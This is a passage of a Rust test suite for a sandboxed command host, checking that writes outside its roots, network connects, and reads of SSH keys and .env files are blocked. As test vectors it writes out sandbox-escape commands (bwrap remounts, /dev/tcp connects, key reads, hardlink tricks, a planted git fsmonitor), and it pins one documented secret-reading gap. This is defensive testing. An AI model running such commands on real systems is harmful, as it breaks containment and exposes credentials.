        // A new bind of the withheld path itself; bwrap and the kernel keep it read-only (the controls below show it
        // mounts, so the refusal is the write's). Then an explicit read-write remount of it.
        format!("bwrap --bind / / --bind {o} {o} touch {o}/pwned-v5"),
        format!("bwrap --bind / / --cap-add ALL sh -c 'mount -o remount,bind,rw {o} && touch {o}/pwned-v6'"),
        format!("HOME={o} {wml} install --extension-id aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"),
    ];
    // Whether a nested bwrap starts, and mounts the re-bind, decides whether the bwrap vectors reach their write.
    if cfg!(target_os = "linux") && std::env::var("WMLHOST_REQUIRE_SANDBOX").as_deref() == Ok("1") {
        for control in ["bwrap --bind / / true".to_string(), format!("bwrap --bind / / --bind {o} {o} true")] {
            let (_, d) = h.run(json!({ "argv": ["sh", "-c", control], "cwd": r }));
            assert_eq!(
                d["code"],
                0,
                "{control} must run here, or a bwrap vector tests nothing: {}",
                text(&h.read_all(&d["stderr"]))
            );
        }
    }
    for script in &vectors {
        // A vector may fail for any reason; what matters is that nothing appears outside.
        let (_, d) = h.run(json!({ "argv": ["sh", "-c", script], "cwd": r }));
        let names: Vec<_> = std::fs::read_dir(&outside).unwrap().map(|e| e.unwrap().file_name()).collect();
        assert!(names.is_empty(), "{script} wrote outside the roots: {names:?} {d}");
    }
    // The second host did run and answer, and its call ended failed: the outside stayed withheld from it.
    let (out, mut frames) = (std::fs::read(r.join("second.out")).unwrap(), vec![]);
    let mut rest = &out[..];
    while rest.len() >= 4 {
        let n = u32::from_ne_bytes(rest[..4].try_into().unwrap()) as usize;
        frames.push(serde_json::from_slice::<Value>(&rest[4..4 + n]).unwrap());
        rest = &rest[4 + n..];
    }
    let done = frames.iter().find(|f| f["event"] == "done" && f["id"] == "c1");
    assert_eq!(done.map(|d| &d["ok"]), Some(&json!(false)), "{frames:?}");
    if cfg!(target_os = "macos") {
        // Its own probe is a second `sandbox-exec`, refused inside the profile: it reports no sandbox (SANDBOX.md).
        let hello = frames.iter().find(|f| f["seq"] == 1).expect("hello answered");
        assert_eq!(hello["value"]["sandbox"]["available"], false, "{hello}");
    }
    h.close();
}

#[test]
fn the_sandbox_keeps_files_that_run_code_later_read_only() {
    let (_d, r) = root();
    assert!(Command::new("git").args(["init", "-q"]).current_dir(&r).status().unwrap().success());
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    // Each target EXISTS when the call starts: that much both sandboxes guarantee. A protected path created during the
    // call is the next test's.
    std::fs::create_dir_all(r.join(".vscode")).unwrap();
    std::fs::write(r.join(".vscode/settings.json"), "{}").unwrap();
    std::fs::write(r.join(".git/hooks/pre-commit"), "#!/bin/sh\n").unwrap();
    for target in [".git/hooks/pre-commit", ".git/config", ".vscode/settings.json"] {
        let script = format!("echo x >> {target}");
        let before = std::fs::read(r.join(target)).ok();
        let (_, d) = h.run(json!({ "argv": ["sh", "-c", script], "cwd": r }));
        assert_ne!(d["code"], 0, "{target} was writable");
        assert_eq!(std::fs::read(r.join(target)).ok(), before, "{target} changed");
    }
    // ...while ordinary git work in the repository still writes.
    std::fs::write(r.join("a"), "a").unwrap();
    let (_, d) = h.run(json!({ "argv": ["git", "add", "a"], "cwd": r }));
    assert_eq!(d["code"], 0, "{}", text(&h.read_all(&d["stderr"])));
    h.close();
}

#[test]
fn the_sandbox_denies_a_network_connect() {
    let (_d, r) = root();
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    listener.set_nonblocking(true).unwrap();
    let port = listener.local_addr().unwrap().port();
    let script = format!("exec 3<>/dev/tcp/127.0.0.1/{port} && echo connected");
    let connected = |l: &TcpListener| l.accept().is_ok();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    // Control: unsandboxed, the same call connects, so the test can see a connection.
    h.ok("configure", json!({ "roots": [r], "sandbox": false }));
    let (_, d) = h.run(json!({ "argv": ["bash", "-c", script], "cwd": r }));
    assert_eq!(d["code"], 0, "control: {}", text(&h.read_all(&d["stderr"])));
    assert!(connected(&listener), "control connection not seen");
    h.ok("configure", json!({ "roots": [r] }));
    let (_, d) = h.run(json!({ "argv": ["bash", "-c", script], "cwd": r }));
    assert_ne!(d["code"], 0, "a sandboxed connect succeeded");
    std::thread::sleep(Duration::from_millis(100));
    assert!(!connected(&listener), "a sandboxed connect reached the listener");
    h.close();
}

#[test]
fn the_sandbox_hides_credential_stores_unless_the_call_names_one() {
    let home = tempfile::tempdir().unwrap();
    let home_r = home.path().canonicalize().unwrap();
    std::fs::create_dir(home_r.join(".ssh")).unwrap();
    std::fs::write(home_r.join(".ssh/id_test"), "PRIVATE").unwrap();
    let (_d, r) = root();
    let mut h = Host::start_with_env(&[("HOME", home_r.to_str().unwrap())]);
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let key = home_r.join(".ssh/id_test");
    // Reached without being named (a directory walk would do this): denied.
    let (_, d) = h.run(json!({ "argv": ["sh", "-c", format!("cat {}", key.display())], "cwd": r }));
    assert_ne!(d["code"], 0);
    assert!(!text(&h.read_all(&d["stdout"])).contains("PRIVATE"));
    // Named as a path argument, flagged secret in the facts the person approved: readable.
    let (f, d) = h.run(json!({ "argv": ["cat", key], "cwd": r, "pathArgs": [{ "arg": 1 }] }));
    assert_eq!(f["paths"][0]["secret"], true);
    assert_eq!(text(&h.read_all(&d["stdout"])), "PRIVATE");
    h.close();
}

/// Naming one file in a credential directory opens that file, never the directory: the private key beside a named public
/// one stays unreadable. Linux used to skip the directory's whole mask for a named path under it.
#[test]
fn naming_a_file_in_a_credential_directory_opens_only_that_file() {
    let home = tempfile::tempdir().unwrap();
    let home_r = home.path().canonicalize().unwrap();
    std::fs::create_dir(home_r.join(".ssh")).unwrap();
    std::fs::write(home_r.join(".ssh/id_test"), "PRIVATE").unwrap();
    std::fs::write(home_r.join(".ssh/id_test.pub"), "PUBLIC").unwrap();
    let (_d, r) = root();
    let mut h = Host::start_with_env(&[("HOME", home_r.to_str().unwrap())]);
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let (key, public) = (home_r.join(".ssh/id_test"), home_r.join(".ssh/id_test.pub"));
    let script = format!("cat \"$1\"; echo; cat {}; ls {}", key.display(), home_r.join(".ssh").display());
    let (f, d) = h.run(json!({ "argv": ["sh", "-c", script, "sh", public], "cwd": r, "pathArgs": [{ "arg": 4 }] }));
    assert_eq!(f["paths"][0]["secret"], true, "{f}");
    let out = text(&h.read_all(&d["stdout"]));
    assert!(out.contains("PUBLIC"), "the named file is readable: {out}");
    assert!(!out.contains("PRIVATE"), "naming the public key opened the private one: {out}");
    assert!(!out.contains("id_test\n"), "naming one file listed the directory: {out}");
    h.close();
}

/// A named path that is a symlink into a credential directory is resolved to the file it names, which alone is opened:
/// the link reads the file, and its siblings stay held.
#[test]
fn a_named_symlink_into_a_credential_directory_opens_only_its_target() {
    let home = tempfile::tempdir().unwrap();
    let home_r = home.path().canonicalize().unwrap();
    std::fs::create_dir(home_r.join(".ssh")).unwrap();
    std::fs::write(home_r.join(".ssh/id_test"), "PRIVATE").unwrap();
    std::fs::write(home_r.join(".ssh/id_test.pub"), "PUBLIC").unwrap();
    let (_d, r) = root();
    std::os::unix::fs::symlink(home_r.join(".ssh/id_test.pub"), r.join("pubkey")).unwrap();
    let mut h = Host::start_with_env(&[("HOME", home_r.to_str().unwrap())]);
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let script = format!("cat \"$1\"; echo; cat {}", home_r.join(".ssh/id_test").display());
    let (f, d) = h.run(json!({ "argv": ["sh", "-c", script, "sh", "pubkey"], "cwd": r, "pathArgs": [{ "arg": 4 }] }));
    assert_eq!(f["paths"][0]["secret"], true, "{f}");
    let out = text(&h.read_all(&d["stdout"]));
    assert!(out.contains("PUBLIC"), "the link reads the named file: {out}");
    assert!(!out.contains("PRIVATE"), "naming a link into ~/.ssh opened a sibling: {out}");
    h.close();
}

/// Naming a held root-top secret re-allows its READ only: the call reads it, and a write, an append, a truncation, a
/// rename or a removal of it fails, under the absent envelope and under `write: "roots"`. Linux used to leave a named
/// file unmasked inside the root's writable bind.
#[test]
fn a_named_root_top_dotenv_file_is_readable_and_not_writable() {
    let (_d, r) = root();
    std::fs::write(r.join(".env"), "DOTENV-SECRET\n").unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let roots_envelope = !cfg!(target_os = "linux") || landlock_abi(&mut h).is_some();
    for cmd in ["echo X >> \"$1\"", "echo X > \"$1\"", ": > \"$1\"", "mv \"$1\" moved.txt", "rm \"$1\""] {
        let args = json!({ "argv": ["sh", "-c", format!("cat \"$1\" && {cmd}"), "sh", ".env"], "cwd": r, "pathArgs": [{ "arg": 4 }] });
        let mut runs = vec![h.run(args.clone())];
        if roots_envelope {
            runs.push(run_envelope(&mut h, args, json!({ "write": "roots", "exec": "any" })));
        }
        for (f, d) in runs {
            assert_eq!(f["paths"][0]["secret"], true, "{f}");
            assert_eq!(text(&h.read_all(&d["stdout"])), "DOTENV-SECRET\n", "{cmd}: the named file is readable");
            assert_ne!(d["code"], 0, "{cmd} on a named .env succeeded: {d}");
            assert_eq!(std::fs::read(r.join(".env")).unwrap(), b"DOTENV-SECRET\n", "{cmd}");
            assert!(!r.join("moved.txt").exists(), "{cmd}");
        }
    }
    h.close();
}

#[test]
fn a_dotenv_file_is_unreadable_unless_named_and_the_facts_say_so() {
    let (_d, r) = root();
    std::fs::write(r.join(".env"), "DOTENV-SECRET\n").unwrap();
    std::fs::write(r.join(".env.local"), "LOCAL-SECRET\n").unwrap();
    std::fs::write(r.join(".envrc"), "not-hidden\n").unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    // Read by a program that does not name it, as a dotenv loader does: denied, and the facts list both files.
    let (f, d) = h.run(json!({ "argv": ["sh", "-c", "cat .env; cat .env.local; cat .envrc"], "cwd": r }));
    assert_eq!(f["hiddenSecrets"], json!([r.join(".env"), r.join(".env.local")]));
    let out = text(&h.read_all(&d["stdout"]));
    assert!(!out.contains("DOTENV-SECRET") && !out.contains("LOCAL-SECRET"), "{out}");
    assert!(out.contains("not-hidden"), ".envrc is not a dotenv file: {out}");
    // Named as a path argument, flagged secret in the facts the person approved: readable, and no longer listed.
    let (f, d) = h.run(json!({ "argv": ["cat", ".env"], "cwd": r, "pathArgs": [{ "arg": 1 }] }));
    assert_eq!(f["paths"][0]["secret"], true);
    assert_eq!(f["hiddenSecrets"], json!([r.join(".env.local")]));
    assert_eq!(text(&h.read_all(&d["stdout"])), "DOTENV-SECRET\n");
    h.close();
}

/// A dotenv template (`.env.example`, `.env.sample`, `.env.template`) is readable and not listed; a hardlink at a
/// root's top to a hidden dotenv file is the same inode under another name, and is held and listed like the file.
#[test]
fn a_dotenv_template_is_readable_and_a_root_top_hardlink_to_a_dotenv_file_is_not() {
    let (_d, r) = root();
    std::fs::write(r.join(".env"), "DOTENV-SECRET\n").unwrap();
    std::fs::write(r.join(".env.example"), "TEMPLATE\n").unwrap();
    std::fs::write(r.join(".env.local"), "LOCAL-SECRET\n").unwrap();
    std::fs::hard_link(r.join(".env"), r.join("notes.txt")).unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let (f, d) = h.run(json!({ "argv": ["sh", "-c", "cat .env.example; cat notes.txt; cat .env.local"], "cwd": r }));
    assert_eq!(f["hiddenSecrets"], json!([r.join(".env"), r.join(".env.local"), r.join("notes.txt")]));
    let out = text(&h.read_all(&d["stdout"]));
    assert!(out.contains("TEMPLATE"), "a template is readable: {out}");
    assert!(!out.contains("DOTENV-SECRET") && !out.contains("LOCAL-SECRET"), "{out}");
    // Named: a template is not secret; a hardlink is, by inode, and naming it is the way through as for the file.
    let (f, _d) = h.run(json!({ "argv": ["cat", ".env.example"], "cwd": r, "pathArgs": [{ "arg": 1 }] }));
    assert_eq!(f["paths"][0]["secret"], false);
    let (f, d) = h.run(json!({ "argv": ["cat", "notes.txt"], "cwd": r, "pathArgs": [{ "arg": 1 }] }));
    assert_eq!(f["paths"][0]["secret"], true, "a hardlink to .env is secret whatever it is called");
    assert_eq!(f["hiddenSecrets"], json!([r.join(".env"), r.join(".env.local")]));
    assert_eq!(text(&h.read_all(&d["stdout"])), "DOTENV-SECRET\n");
    // A template that IS the .env inode stays secret.
    std::fs::remove_file(r.join(".env.example")).unwrap();
    std::fs::hard_link(r.join(".env"), r.join(".env.example")).unwrap();
    let (f, _d) = h.run(json!({ "argv": ["cat", ".env.example"], "cwd": r, "pathArgs": [{ "arg": 1 }] }));
    assert_eq!(f["paths"][0]["secret"], true, "a template that is a hardlink to .env is secret");
    h.close();
}

/// A hardlink in one root to a dotenv file at another root's top is held by inode across roots: listed when not named,
/// and flagged secret (so the call asks) and readable when named.
#[test]
fn a_cross_root_hardlink_to_a_dotenv_file_is_held_and_flagged_secret_when_named() {
    let (_d, a) = root();
    let (_e, b) = root();
    std::fs::write(a.join(".env"), "DOTENV-SECRET\n").unwrap();
    match std::fs::hard_link(a.join(".env"), b.join("cross.txt")) {
        Ok(()) => {}
        // Two temp dirs on different filesystems: no hardlink between them to test.
        Err(e) if e.kind() == std::io::ErrorKind::CrossesDevices => {
            eprintln!(
                "skipped: the two temp dirs are on different filesystems, so no hardlink between them can be made"
            );
            return;
        }
        Err(e) => panic!("the cross-root hardlink could not be made: {e}"),
    }
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [a, b] }));
    let (f, d) =
        h.run(json!({ "argv": ["sh", "-c", "cat ../*/cross.txt; cat \"$0\"", b.join("cross.txt")], "cwd": a }));
    let mut held = vec![a.join(".env"), b.join("cross.txt")];
    held.sort();
    assert_eq!(f["hiddenSecrets"], json!(held));
    assert!(!text(&h.read_all(&d["stdout"])).contains("DOTENV-SECRET"));
    let (f, d) = h.run(json!({ "argv": ["cat", b.join("cross.txt")], "cwd": a, "pathArgs": [{ "arg": 1 }] }));
    assert_eq!(f["paths"][0]["secret"], true, "the cross-root link is secret by inode");
    assert_eq!(f["hiddenSecrets"], json!([a.join(".env")]));
    assert_eq!(text(&h.read_all(&d["stdout"])), "DOTENV-SECRET\n");
    h.close();
}

/// A held dotenv file cannot be renamed, removed or written, nor a root-top hardlink to one: a rename needs no read,
/// and a renamed `.env` would be read by the next call under a name nothing holds. A template stays writable.
#[test]
fn a_held_dotenv_file_cannot_be_renamed_removed_or_written() {
    let (_d, r) = root();
    std::fs::write(r.join(".env"), "DOTENV-SECRET\n").unwrap();
    std::fs::write(r.join(".env.example"), "TEMPLATE\n").unwrap();
    std::fs::hard_link(r.join(".env"), r.join("notes.txt")).unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    for cmd in
        ["mv .env moved.txt", "mv notes.txt moved.txt", "rm .env", "rm notes.txt", "echo X >> .env", "echo X > .env"]
    {
        let (_f, d) = h.run(json!({ "argv": ["sh", "-c", cmd], "cwd": r }));
        assert_ne!(d["code"], 0, "{cmd} succeeded: {d}");
        assert!(!r.join("moved.txt").exists(), "{cmd}");
        assert_eq!(std::fs::read(r.join(".env")).unwrap(), b"DOTENV-SECRET\n", "{cmd}");
        assert_eq!(std::fs::read(r.join("notes.txt")).unwrap(), b"DOTENV-SECRET\n", "{cmd}");
    }
    let (_f, d) = h.run(json!({ "argv": ["sh", "-c", "echo NEW > .env.example"], "cwd": r }));
    assert_eq!(d["code"], 0, "a template is writable: {d}");
    assert_eq!(std::fs::read(r.join(".env.example")).unwrap(), b"NEW\n");
    // On macOS no dotenv name can be made either, the bootstrap copy from a template included (`host-plain` is the way
    // through); Linux masks only the files a call starts with, so there the copy makes a new name, held from the next call.
    let (_f, d) = h.run(json!({ "argv": ["sh", "-c", "cp .env.example .env.production"], "cwd": r }));
    if cfg!(target_os = "macos") {
        assert_ne!(d["code"], 0, "the bootstrap copy made a dotenv name: {d}");
        assert!(!r.join(".env.production").exists());
    } else {
        assert_eq!(d["code"], 0, "{d}");
        let (f, _d) = h.run(json!({ "argv": ["true"], "cwd": r }));
        assert!(f["hiddenSecrets"].as_array().unwrap().contains(&json!(r.join(".env.production"))), "{f}");
    }
    // Overwriting a held one fails on both: the write deny on macOS, the read-only `/dev/null` bind on Linux.
    let (_f, d) = h.run(json!({ "argv": ["sh", "-c", "cp .env.example .env"], "cwd": r }));
    assert_ne!(d["code"], 0, "the bootstrap copy overwrote .env: {d}");
    assert_eq!(std::fs::read(r.join(".env")).unwrap(), b"DOTENV-SECRET\n");
    h.close();
}

/// What a dotenv loader meets: the read of a held file fails on both platforms, with nothing of it printed. On Linux
/// the file is a bind of `/dev/null` and bubblewrap's binds are `nodev`, so the open is EACCES; on macOS the profile's
/// deny is EPERM. `hiddenSecrets` says which file and why.
#[test]
fn a_held_dotenv_read_fails_with_the_platforms_refusal() {
    let (_d, r) = root();
    std::fs::write(r.join(".env"), "DOTENV-SECRET\n").unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let (f, d) = h.run(json!({ "argv": ["cat", ".env"], "cwd": r }));
    assert_eq!(f["hiddenSecrets"], json!([r.join(".env")]));
    assert_ne!(d["code"], 0);
    assert_eq!(text(&h.read_all(&d["stdout"])), "");
    let err = text(&h.read_all(&d["stderr"]));
    let want = if cfg!(target_os = "macos") { "Operation not permitted" } else { "Permission denied" };
    assert!(err.contains(want), "{err}");
    h.close();
}

/// A symlink at a root's top with a held name is what a loader opens: it is listed, and the regular file it resolves to
/// is held with it on both platforms, inside the roots or outside every one. A dangling one is not listed.
#[test]
fn a_root_top_symlink_named_as_a_dotenv_file_is_held_with_its_target() {
    let (_d, r) = root();
    let (_o, o) = root();
    std::fs::write(r.join("config.txt"), "LINKED-SECRET\n").unwrap();
    std::fs::write(o.join("prod"), "OUTSIDE-SECRET\n").unwrap();
    std::os::unix::fs::symlink("config.txt", r.join(".env")).unwrap();
    std::os::unix::fs::symlink(o.join("prod"), r.join(".env.production")).unwrap();
    std::os::unix::fs::symlink("missing", r.join(".env.local")).unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let script = format!("cat .env; cat config.txt; cat .env.production; cat {}", o.join("prod").display());
    let (f, d) = h.run(json!({ "argv": ["sh", "-c", script], "cwd": r }));
    let mut held = vec![r.join(".env"), r.join(".env.production"), r.join("config.txt"), o.join("prod")];
    held.sort();
    assert_eq!(f["hiddenSecrets"], json!(held));
    let out = text(&h.read_all(&d["stdout"]));
    assert!(!out.contains("LINKED-SECRET") && !out.contains("OUTSIDE-SECRET"), "{out}");
    h.close();
}

/// A template that a root-top held-name link resolves to is the live env file: held for reading and for writing on both
/// platforms, through the link and by its own name. A template nothing points at stays readable and writable.
#[test]
fn a_template_a_held_name_links_to_is_held_for_reading_and_writing() {
    let (_d, r) = root();
    std::fs::write(r.join(".env.example"), "LIVE-SECRET\n").unwrap();
    std::fs::write(r.join(".env.sample"), "TEMPLATE\n").unwrap();
    std::os::unix::fs::symlink(".env.example", r.join(".env")).unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let (f, d) = h.run(json!({ "argv": ["sh", "-c", "cat .env.example; cat .env; cat .env.sample"], "cwd": r }));
    assert_eq!(f["hiddenSecrets"], json!([r.join(".env"), r.join(".env.example")]));
    let out = text(&h.read_all(&d["stdout"]));
    assert!(!out.contains("LIVE-SECRET"), "{out}");
    assert!(out.contains("TEMPLATE"), "an unlinked template is readable: {out}");
    for cmd in ["echo X >> .env.example", "echo X > .env.example", "echo X >> .env"] {
        let (_f, d) = h.run(json!({ "argv": ["sh", "-c", cmd], "cwd": r }));
        assert_ne!(d["code"], 0, "{cmd} succeeded: {d}");
        assert_eq!(std::fs::read(r.join(".env.example")).unwrap(), b"LIVE-SECRET\n", "{cmd}");
    }
    let (_f, d) = h.run(json!({ "argv": ["sh", "-c", "echo NEW > .env.sample"], "cwd": r }));
    assert_eq!(d["code"], 0, "an unlinked template is writable: {d}");
    assert_eq!(std::fs::read(r.join(".env.sample")).unwrap(), b"NEW\n");
    h.close();
}

/// A file outside every root cannot be hardlinked into one, so a later write through the in-root name never lands on the
/// outside inode: macOS refuses the link by its profile, Linux by the mount each root is (EXDEV). The write after the
/// refused link makes a new, unrelated file. Measured under the default scope and under the `write: "roots"` envelope,
/// which is given on `start` (an unknown `configure` key is ignored). The roots pass links into an existing
/// subdirectory, so the top level's name-immutable deny cannot be what refuses it and the inode rule is measured there
/// too.
#[test]
fn a_file_outside_every_root_cannot_be_hardlinked_into_one() {
    use std::os::unix::fs::MetadataExt;
    let (_d, r) = root();
    let (_o, o) = root();
    std::fs::write(o.join("victim"), "ORIGINAL\n").unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    std::fs::create_dir(r.join("sub")).unwrap();
    h.ok("configure", json!({ "roots": [r] }));
    for write in [None, Some("roots")] {
        let dir = if write.is_some() { r.join("sub") } else { r.clone() };
        let _ = std::fs::remove_file(dir.join("x"));
        let script = format!("ln {} x; echo LN=$?; echo PWNED >> x", o.join("victim").display());
        let args = json!({ "argv": ["sh", "-c", script], "cwd": dir });
        let (_f, d) = match write {
            Some(w) => run_envelope(&mut h, args, json!({ "write": w, "exec": "any" })),
            None => h.run(args),
        };
        let out = text(&h.read_all(&d["stdout"]));
        let err = text(&h.read_all(&d["stderr"]));
        assert!(out.contains("LN=") && !out.contains("LN=0"), "the link was made ({write:?}): {out} {err}");
        let want = if cfg!(target_os = "macos") { "Operation not permitted" } else { "Invalid cross-device link" };
        assert!(err.contains(want), "refused by another mechanism than measured ({write:?}): {err}");
        assert_eq!(std::fs::read(o.join("victim")).unwrap(), b"ORIGINAL\n", "{write:?}");
        assert_eq!(std::fs::metadata(o.join("victim")).unwrap().nlink(), 1, "{write:?}");
        assert_eq!(std::fs::read(dir.join("x")).unwrap(), b"PWNED\n", "the write made a new file ({write:?})");
        let applied = json!({ "write": write.unwrap_or("today"), "exec": "any" });
        assert_eq!(d["envelope"], applied, "done reports what was applied ({write:?})");
    }
    h.close();
}

/// The documented gap: a hardlink at a root's top whose other name is a DEEPER dotenv file is not held, since the host
/// matches a top-level link only against the dotenv files it finds at a root's top. It reads the secret on both
/// platforms. This row pins the gap; it fails when the gap closes, and then the docs change with it.
#[test]
fn a_root_top_hardlink_to_a_deeper_dotenv_file_is_the_documented_gap() {
    let (_d, r) = root();
    std::fs::create_dir(r.join("app")).unwrap();
    std::fs::write(r.join("app/.env"), "NESTED\n").unwrap();
    std::fs::hard_link(r.join("app/.env"), r.join("notes.txt")).unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let (f, d) = h.run(json!({ "argv": ["cat", "notes.txt"], "cwd": r }));
    assert_eq!(f["hiddenSecrets"], json!([]), "a link to a deeper dotenv file is not listed");
    assert_eq!(text(&h.read_all(&d["stdout"])), "NESTED\n", "the gap is open");
    h.close();
}

/// macOS denies a dotenv file at any depth; Linux masks only a root's top (docs/SANDBOX.md, the documented gap).
#[cfg(target_os = "macos")]
#[test]
fn a_nested_dotenv_file_is_unreadable_on_macos() {
    let (_d, r) = root();
    std::fs::create_dir(r.join("app")).unwrap();
    std::fs::write(r.join("app/.env.production"), "NESTED-SECRET\n").unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let (f, d) = h.run(json!({ "argv": ["sh", "-c", "cat app/.env.production"], "cwd": r }));
    assert_eq!(f["hiddenSecrets"], json!([]), "only a root's top is listed");
    assert!(!text(&h.read_all(&d["stdout"])).contains("NESTED-SECRET"));
    h.close();
}

#[test]
fn held_output_is_hidden_from_children() {
    let (_d, r) = root();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let (_, d) = h.run(json!({ "argv": ["echo", "first-output"], "cwd": r }));
    assert_eq!(d["code"], 0);
    // The store is $TMPDIR/../../out; a sandboxed child must not list or read it.
    let (_, d) = h.run(json!({ "argv": ["sh", "-c", "cat \"$TMPDIR\"/../../out/*"], "cwd": r }));
    assert!(!text(&h.read_all(&d["stdout"])).contains("first-output"));
    h.close();
}

#[test]
fn git_status_does_not_write_the_index() {
    let (_d, r) = root();
    let git = |args: &[&str]| assert!(Command::new("git").args(args).current_dir(&r).status().unwrap().success());
    git(&["init", "-q"]);
    std::fs::write(r.join("a"), "a").unwrap();
    git(&["add", "a"]);
    // Touch the file so its stat data is stale: a plain `git status` would refresh the index here.
    std::thread::sleep(Duration::from_millis(1100));
    std::fs::write(r.join("a"), "a").unwrap();
    let before = std::fs::metadata(r.join(".git/index")).unwrap().modified().unwrap();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r], "sandbox": false }));
    let (_, d) = h.run(json!({ "argv": ["git", "status", "--short"], "cwd": r }));
    assert_eq!(d["code"], 0);
    assert_eq!(
        std::fs::metadata(r.join(".git/index")).unwrap().modified().unwrap(),
        before,
        "git status refreshed the index"
    );
    h.close();
}

// --- the repository's own config, and what a recursive reader reaches (rulings of 2026-10-15) ---

#[test]
fn a_planted_fsmonitor_does_not_run_and_the_facts_say_the_config_runs_code() {
    let (_d, r) = root();
    let git = |args: &[&str]| assert!(Command::new("git").args(args).current_dir(&r).status().unwrap().success());
    git(&["init", "-q"]);
    let marker = r.join("fsmonitor-ran");
    git(&["config", "core.fsmonitor", &format!("touch {}; false", marker.display())]);
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r], "sandbox": false }));
    let (f, d) = h.run(json!({ "argv": ["git", "status", "--short"], "cwd": r }));
    assert_eq!(d["code"], 0, "{}", text(&h.read_all(&d["stderr"])));
    assert!(!marker.exists(), "the repository's fsmonitor ran");
    assert_eq!(f["repoConfigRunsCode"], true);
    assert_eq!(f["repo"]["root"], json!(r));
    assert!(f["repo"]["reasons"][0].as_str().unwrap().starts_with("core.fsmonitor"), "{f}");
    h.close();
}

/// Makes `dir` a git directory with no work tree, whose config holds a key to look for and an alias that would make
/// `marker`.
fn bare_with_a_key(dir: &Path, marker: &Path) {
    std::fs::create_dir_all(dir).unwrap();
    let git = |args: &[&str]| assert!(Command::new("git").args(args).current_dir(dir).status().unwrap().success());
    git(&["init", "-q", "--bare", "."]);
    git(&["--git-dir=.", "config", "wml.probe", "here"]);
    git(&["--git-dir=.", "config", "alias.wmlprobe", &format!("!touch '{}'", marker.display())]);
}

/// The repository the facts describe is the one a call's git uses: one it finds by `.git`, or one the argv names. In a
/// directory with a git directory's contents and another name, git finds none, reads no key and runs no alias.
#[test]
fn a_calls_git_uses_a_repository_it_finds_by_dot_git_or_one_its_argv_names() {
    let (_d, r) = root();
    assert!(Command::new("git").args(["init", "-q"]).current_dir(&r).status().unwrap().success());
    let marker = r.join("alias-ran");
    let mut names = vec!["plain", "x.git", ".gitx", ".git/other"];
    if cfg!(target_os = "linux") {
        // Other directories than `.git/modules` and `.git/worktrees` there; one and the same on macOS (the next row).
        names.extend([".GIT/Modules/m", ".git/WORKTREES/w"]);
    }
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    for name in names {
        let dir = r.join(name);
        bare_with_a_key(&dir, &marker);
        let mut run = |args: &[&str]| {
            let argv: Vec<&str> = ["git"].iter().chain(args).copied().collect();
            let (f, d) = h.run(json!({ "argv": argv, "cwd": dir }));
            assert_eq!(f["repo"]["root"], json!(r), "{name}: {f}");
            assert_eq!(f["repoConfigRunsCode"], false, "{name}: {f}");
            (d["code"].clone(), text(&h.read_all(&d["stdout"])), text(&h.read_all(&d["stderr"])))
        };
        let (code, _, err) = run(&["rev-parse", "--git-dir"]);
        assert_eq!(code, 128, "{name}: {err}");
        assert!(err.contains("safe.bareRepository"), "git's own words reach the caller: {err}");
        let (code, out, _) = run(&["config", "wml.probe"]);
        assert_eq!((code, out.as_str()), (json!(1), ""), "{name}: a key was read");
        let (code, _, err) = run(&["wmlprobe"]);
        assert_ne!(code, 0, "{name}: {err}");
        assert!(!marker.exists(), "{name}: the alias ran");
        let (code, out, err) = run(&["--git-dir", ".", "config", "wml.probe"]);
        assert_eq!((code, out.as_str()), (json!(0), "here\n"), "{name}, named by the argv: {err}");
    }
    let (_, d) = h.run(json!({ "argv": ["git", "rev-parse", "--git-dir"], "cwd": r.join(".git") }));
    assert_eq!(d["code"], 0, "inside an ordinary `.git`: {}", text(&h.read_all(&d["stderr"])));
    h.close();
}

/// A mirror clone has no `.git` to find, so a call's git uses it only when the argv names it.
#[test]
fn a_mirror_clone_is_used_when_the_argv_names_it() {
    let (_d, r) = root();
    let git = |args: &[&str]| assert!(Command::new("git").args(args).current_dir(&r).status().unwrap().success());
    git(&["init", "-q", "work"]);
    let id = ["-C", "work", "-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false"];
    git(&[&id[..], &["commit", "-q", "--allow-empty", "-m", "only"]].concat());
    git(&["clone", "-q", "--mirror", "work", "mirror"]);
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let (_, d) = h.run(json!({ "argv": ["git", "log", "--format=%s"], "cwd": r.join("mirror") }));
    assert_eq!(d["code"], 128, "{d}");
    let argv = json!(["git", "--git-dir", ".", "log", "--format=%s"]);
